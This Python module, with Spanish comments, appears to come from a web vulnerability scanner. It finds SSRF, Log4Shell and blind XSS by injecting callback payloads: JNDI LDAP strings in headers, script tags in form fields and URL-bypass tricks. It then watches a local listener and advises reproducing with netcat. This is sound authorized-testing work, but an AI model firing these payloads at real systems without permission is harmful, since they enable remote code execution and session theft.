"""Fallos que en la página no se notan, pero hacen que el servidor llame a otro sitio.

En cada petición va una dirección de este equipo que solo conoce ella. Si alguien la abre, se sabe qué la abrió y desde dónde.
"""

from __future__ import annotations

import json
import re
import secrets
import socket
import time
from collections.abc import Iterable, Iterator
from dataclasses import dataclass
from urllib.parse import quote, urlsplit

from .. import externas
from ..alcance import es_privada
from ..analisis.parametros import clasificar
from ..analisis.puntos import Punto
from ..modelo import TU_SERVIDOR, Hallazgo, cuenta, limpiar, orden_curl
from ..motor import Contexto
from ..oyente import Llamada, Oyente, eco
from ..sesion import Sesion
from . import envios, vulns
from .comun import base_de, webs_principales

ESPERA = 5  # por si el servidor contesta antes de abrirla
ESPERA_DE_PERSONAS = 75  # los laboratorios imitan a alguien que mira su buzón una vez por minuto
PARA_NUCLEI = {"normal": 30, "profundo": 200}
EN_REGISTROS = ("User-Agent", "Referer", "X-Forwarded-For", "X-Api-Version", "Accept-Language", "Authorization")
_EQUIPO = re.compile(r"(?i)^(?:localhost|[a-z0-9_-]+(?:\.[a-z0-9_-]+)+)(?::\d+)?(?:/\S*)?$")
_A_MANO = f"Para repetirlo, escucha en tu equipo con «nc -lvnp 8000» y pon tu IP y ese puerto donde dice {TU_SERVIDOR}."


@dataclass(frozen=True)
class Cebo:
    """Dónde se puso una de esas direcciones."""
    tipo: str
    url: str
    donde: str  # el parámetro o la cabecera
    reproducir: str
    leido: bool = False  # la respuesta traía lo que hay en ella


def ejecutar(ctx: Contexto) -> str:
    bases, puntos = webs_principales(ctx), [*vulns.elegir_puntos(ctx), *envios.puntos(ctx)]
    oyentes = {b: o for b in bases if (o := _oyente(ctx, b))}
    _confesar(ctx, [p for p in puntos if base_de(p.url) not in oyentes])
    if not oyentes:
        return "en internet nadie puede llamar a este equipo sin más" if bases else "no hay sitios web que probar"
    puestas, encontrados = probar(ctx, puntos, bases)
    return f"{cuenta(puestas, 'dirección puesta', 'direcciones puestas')}, {cuenta(encontrados, 'hallazgo', 'hallazgos')}"


def probar(ctx: Contexto, puntos: list[Punto], portadas: Iterable[str] = ()) -> tuple[int, int]:
    """Cuántas direcciones se han dejado por ahí y cuántas se han abierto ya. Al final del escaneo se vuelve a mirar."""
    oyentes = {b: o for b in {*map(base_de, (p.url for p in puntos)), *portadas} if (o := _oyente(ctx, b))}
    suyos = [p for p in puntos if base_de(p.url) in oyentes]
    cebos: dict[str, Cebo] = {}
    for _, puestos in ctx.paralelo(lambda b: _en_cabeceras(ctx, oyentes[b], b), [b for b in portadas if b in oyentes]):
        cebos |= puestos or {}
    for _, puestos in ctx.paralelo(lambda p: _en_punto(ctx, oyentes[base_de(p.url)], p), suyos, titulo="que el servidor llame"):
        cebos |= puestos or {}
    if cebos:
        limite, sesion = time.monotonic() + (ESPERA_DE_PERSONAS if any(p.cuerpo is not None for p in suyos) else ESPERA), ctx.cliente.sesion
        ctx.al_acabar.append(lambda: _por_si_alguien_la_abre(ctx, cebos, limite, sesion))
    return len(cebos), _recoger(ctx, cebos)


def _oyente(ctx: Contexto, base: str) -> Oyente | None:
    """Quien escucha las llamadas de ese sitio, en la dirección por la que se llega a él."""
    web = ctx.estado.webs.get(base, {})
    dada, puerto = ctx.opciones.escucha, 0
    if dada:
        ip, _, escrito = dada.rpartition(":") if re.search(r"(?:\]|^[^:]+):\d+$", dada) else (dada, "", "0")
        ip, puerto = ip.strip("[]"), int(escrito)
    else:
        del_sitio = web.get("ip") or web.get("host", "")
        if not es_privada(del_sitio) or ctx.opciones.proxy or not (ip := _por_donde(del_sitio)):
            return None
    if ip not in ctx.oyentes:
        try:
            ctx.oyentes[ip] = Oyente(ip, puerto)
        except OSError as e:
            ctx.nota(f"No se pudo escuchar en {ip}{f':{puerto}' if puerto else ''} ({limpiar(e.strerror or str(e), 80)}): no se sabe si el servidor visita direcciones de fuera.")
            return None
    return ctx.oyentes[ip]


def _por_donde(ip: str) -> str:
    """La dirección de este equipo que ve quien está en esa IP. No envía nada."""
    try:
        with socket.socket(socket.AF_INET6 if ":" in ip else socket.AF_INET, socket.SOCK_DGRAM) as s:
            s.connect((ip, 9))
            return s.getsockname()[0]
    except OSError:
        return ""


def _confesar(ctx: Contexto, fuera: list[Punto]) -> None:
    con_nuclei = ctx.opciones.oast and ctx.opciones.externas and externas.instalada("nuclei")
    if not con_nuclei and (n := sum(1 for p in fuera for _ in _que_parecen_direcciones(p))):
        ctx.nota(f"No se buscó si el servidor visita la dirección que se le dé (SSRF) en {cuenta(n, 'parámetro', 'parámetros')}: hace falta nuclei, o decir con --escucha a qué dirección tuya puede llamar.")


def _que_parecen_direcciones(punto: Punto) -> Iterator[tuple[str, str]]:
    if not punto.trozo:
        yield from ((n, v) for n, v in dict(punto.parametros).items() if "ssrf" in clasificar(n, v) or _EQUIPO.match(v))


# ---- dónde se ponen ----------------------------------------------------------

def _en_punto(ctx: Contexto, oyente: Oyente, punto: Punto) -> dict[str, Cebo]:
    if punto.cuerpo is not None:
        return _en_formulario(ctx, oyente, punto)
    puestos = {}
    for nombre, valor in dict(punto.parametros).items():
        for tipo, molde in _moldes(oyente, "" if punto.trozo else nombre, valor):
            sena = oyente.sena()
            prueba = punto.con(nombre, quote(molde.format(sena), safe=""))
            r = prueba.pedir(ctx)
            puestos[sena] = Cebo(tipo, punto.url, nombre, prueba.curl(), r is not None and eco(sena) in r.texto)
    return puestos


def _moldes(oyente: Oyente, nombre: str, valor: str) -> Iterator[tuple[str, str]]:
    """Las formas de escribir la dirección, según lo que hubiera en el parámetro. Sin nombre, es un trozo de la ruta."""
    yield "log4shell", f"${{{{jndi:ldap://{oyente.sitio}/{{}}}}}}"
    if not nombre:
        return
    yield "ssrf", f"http://{oyente.sitio}/{{}}"
    if "//" not in valor and ("ssrf" in clasificar(nombre, valor) or _EQUIPO.match(valor)):
        yield "ssrf", f"{oyente.sitio}/{{}}"
    if (suyo := urlsplit(valor).netloc) and not re.search(r"[{}@]", suyo):  # un filtro que solo mira cómo empieza
        yield "ssrf", f"http://{suyo}@{oyente.sitio}/{{}}"


def _libres(ctx: Contexto, cabeceras: Iterable[str]) -> list[str]:
    """Las que no fija el alcance: hay programas que reconocen así a quien tiene permiso."""
    suyas = {c.lower() for c in ctx.alcance.cabeceras} | ({"user-agent"} if ctx.alcance.agente else set())
    return [c for c in cabeceras if c.lower() not in suyas]


def _en_cabeceras(ctx: Contexto, oyente: Oyente, base: str) -> dict[str, Cebo]:
    """Muchos programas de Java apuntan en su registro lo que dicen las cabeceras. Van todas en una petición, cada una con la suya."""
    inicio, senas = ctx.estado.webs[base]["inicio"], {c: oyente.sena() for c in _libres(ctx, EN_REGISTROS)}
    valores = {c: f"${{jndi:ldap://{oyente.sitio}/{sena}}}" for c, sena in senas.items()}
    ctx.pedir(inicio, cabeceras=valores)
    return {sena: Cebo("log4shell", inicio, c, orden_curl(inicio, cabeceras={c: valores[c]})) for c, sena in senas.items()}


def _en_formulario(ctx: Contexto, oyente: Oyente, punto: Punto) -> dict[str, Cebo]:
    """Un solo envío: una dirección donde se pide una dirección y, donde se escribe, una etiqueta que carga un guion vacío."""
    donde, puestas = punto.pagina or punto.url, []

    def etiqueta(campo: str) -> str:
        puestas.append((sena := oyente.sena(), "xss-ciego", campo))
        return f'"><script src={oyente.url(sena)}.js></script>'

    def para_registros(campo: str) -> str:
        puestas.append((sena := oyente.sena(), "log4shell", campo))
        return f"${{jndi:ldap://{oyente.sitio}/{sena}}}"
    direcciones = [n for n, _ in _que_parecen_direcciones(punto)]
    for nombre in direcciones:
        puestas.append((sena := oyente.sena(), "ssrf", nombre))
        punto = punto.con(nombre, quote(oyente.url(sena), safe=""))
    for nombre in punto.de_texto:
        if nombre not in direcciones:
            punto = punto.con(nombre, quote(etiqueta(nombre) + para_registros(nombre), safe=""))
    if not puestas:
        return {}
    cabeceras = {c: etiqueta(c) for c in _libres(ctx, ["User-Agent"])}  # quien lee el aviso suele ver también con qué navegador se envió
    r = punto.pedir(ctx, cabeceras)
    if r is None:
        return {}
    con_cabeceras = orden_curl(punto.url, punto.metodo, cabeceras, punto.cuerpo or "")
    return {s: Cebo(tipo, donde, campo, con_cabeceras if campo in cabeceras else punto.curl(), eco(s) in r.texto) for s, tipo, campo in puestas}


# ---- quién ha llamado ----------------------------------------------------------

def _recoger(ctx: Contexto, cebos: dict[str, Cebo]) -> int:
    """Uno por sitio donde se puso, aunque haya llamado con varias formas de escribirla."""
    vistos: dict[tuple[str, str, str], Hallazgo] = {}
    for sena, cebo in sorted(cebos.items(), key=lambda x: not x[1].leido):
        oyente, llamada = next(((o, l) for o in ctx.oyentes.values() for l in o.llamadas(sena)), (None, None))
        if llamada and (llamada.como == "LDAP") == (cebo.tipo == "log4shell"):
            vistos.setdefault((cebo.tipo, urlsplit(cebo.url).path, cebo.donde), _hallazgo(cebo, llamada, oyente))
    for h in vistos.values():
        ctx.hallazgo(h)
    return len(vistos)


def _por_si_alguien_la_abre(ctx: Contexto, cebos: dict[str, Cebo], limite: float, sesion: Sesion | None) -> None:
    """Lo que se deja en un formulario lo lee una persona, o quien la imita, cuando le toca. Quien abre uno suele abrirlos todos seguidos."""
    empezo = time.monotonic()
    while (quedan := limite - time.monotonic()) > 0 and not ctx.cancelado.wait(min(1, quedan)):
        ctx.consola.avance("por si alguien abre lo enviado", int(time.monotonic() - empezo), max(1, int(limite - empezo)))
        if any(c.tipo == "xss-ciego" and o.llamadas(s) for s, c in cebos.items() for o in ctx.oyentes.values()):
            limite = min(limite, time.monotonic() + ESPERA)
    with ctx.cliente.como(sesion):
        _recoger(ctx, cebos)


def _hallazgo(cebo: Cebo, llamada: Llamada, oyente: Oyente) -> Hallazgo:
    quien = f" y dice ser «{limpiar(llamada.con, 100)}»" if llamada.con else ""
    evidencia = f"{llamada.de} abrió por {llamada.como} una dirección de este equipo que solo iba en esa petición{quien}"
    orden = cebo.reproducir.replace(oyente.sitio, TU_SERVIDOR).replace(quote(oyente.sitio, safe=""), TU_SERVIDOR)  # cuando alguien lo repita, aquí ya no escucha nadie
    comunes = {"activo": base_de(cebo.url), "url": cebo.url, "parametro": cebo.donde, "evidencia": evidencia, "reproducir": orden, "fase": "llamadas"}
    if cebo.tipo == "log4shell":
        return Hallazgo(
            "log4shell", "Log4Shell: el servidor carga código de donde le digan (CVE-2021-44228)", "critica", "confirmada", **comunes,
            descripcion=f"El programa apunta en su registro lo que recibe, y al apuntarlo se conecta adonde diga el texto. Quien lo aproveche ejecuta lo que quiera en el servidor. {_A_MANO}",
            remedio="Actualiza Log4j a la 2.17.1 o posterior, también dentro de los programas de terceros.", referencias=["https://logging.apache.org/security.html"])
    if cebo.tipo == "xss-ciego":
        return Hallazgo(
            "xss-ciego", "Lo que se escribe aquí se ejecuta en el navegador de quien lo lee", "alta", "confirmada", **comunes,
            descripcion=f"El texto no sale en ninguna página que se vea desde fuera, pero alguien lo abrió y su navegador cargó el guion que llevaba. Suele ser quien administra el sitio, así que con eso se le puede quitar la sesión. {_A_MANO}",
            remedio="Escapa la salida según el contexto también en las páginas internas.", referencias=["https://portswigger.net/web-security/cross-site-scripting/stored"])
    de_persona = llamada.con.startswith("Mozilla/") and not cebo.leido  # quizá la abrió alguien al leer lo enviado, y no el servidor
    return Hallazgo(**_ssrf(cebo.leido, "probable" if de_persona else "confirmada"), **comunes)


def _ssrf(leido: bool, confianza: str = "confirmada") -> dict:
    return {
        "tipo": "ssrf", "titulo": "El servidor visita la dirección que le digas (SSRF)", "severidad": "alta" if leido else "media", "confianza": confianza,
        "descripcion": "Quien use la página puede mandar al servidor adonde quiera, también a equipos de dentro que no se ven desde internet."
                       + (" Además, la respuesta enseña lo que encuentra allí." if leido else " Lo que encuentra no sale en la respuesta.") + f" {_A_MANO}",
        "remedio": "Deja solo los destinos que hagan falta, comprueba la IP a la que se va a conectar y no sigas redirecciones.", "referencias": ["https://portswigger.net/web-security/ssrf"]}


# ---- en internet, con nuclei ------------------------------------------------------

def para_nuclei(ctx: Contexto, base: str) -> dict[str, tuple[str, Hallazgo]]:
    """Una plantilla por parámetro que parezca una dirección: nuclei pone la suya y mira si la visitan. Con lo que se apunta si es que sí."""
    if not ctx.opciones.oast or ctx.opciones.escucha or es_privada(ctx.estado.webs[base].get("ip", "")):
        return {}
    propias = {}
    suyos = [p for p in vulns.elegir_puntos(ctx) if base_de(p.url) == base and p.cuerpo is None]
    candidatos = [(p, n) for p in suyos for n, _ in _que_parecen_direcciones(p) if not re.search(r"\{\{|\}\}|§", p.url)]  # nuclei los tomaría por órdenes suyas
    for punto, nombre in candidatos[:PARA_NUCLEI.get(ctx.opciones.modo, 30)]:
        ident, partes = f"ojo-ssrf-{secrets.token_hex(4)}", urlsplit(punto.con(nombre, "http%3A%2F%2F{{interactsh-url}}%2F").url)
        plantilla = {"id": ident, "info": {"name": "SSRF", "author": "ojo", "severity": "medium"}, "http": [{
            "method": "GET", "path": [f"{{{{BaseURL}}}}{partes.path}?{partes.query}"], "matchers": [{"type": "word", "part": "interactsh_protocol", "words": ["http"]}]}]}
        propias[ident] = json.dumps(plantilla), Hallazgo(  # nuclei las lee en YAML, y todo JSON lo es
            **_ssrf(False), activo=base, url=punto.url, parametro=nombre, evidencia="nuclei puso ahí una dirección suya y el servidor la abrió por HTTP",
            reproducir=punto.con(nombre, quote(f"http://{TU_SERVIDOR}/", safe="")).curl())
    return propias
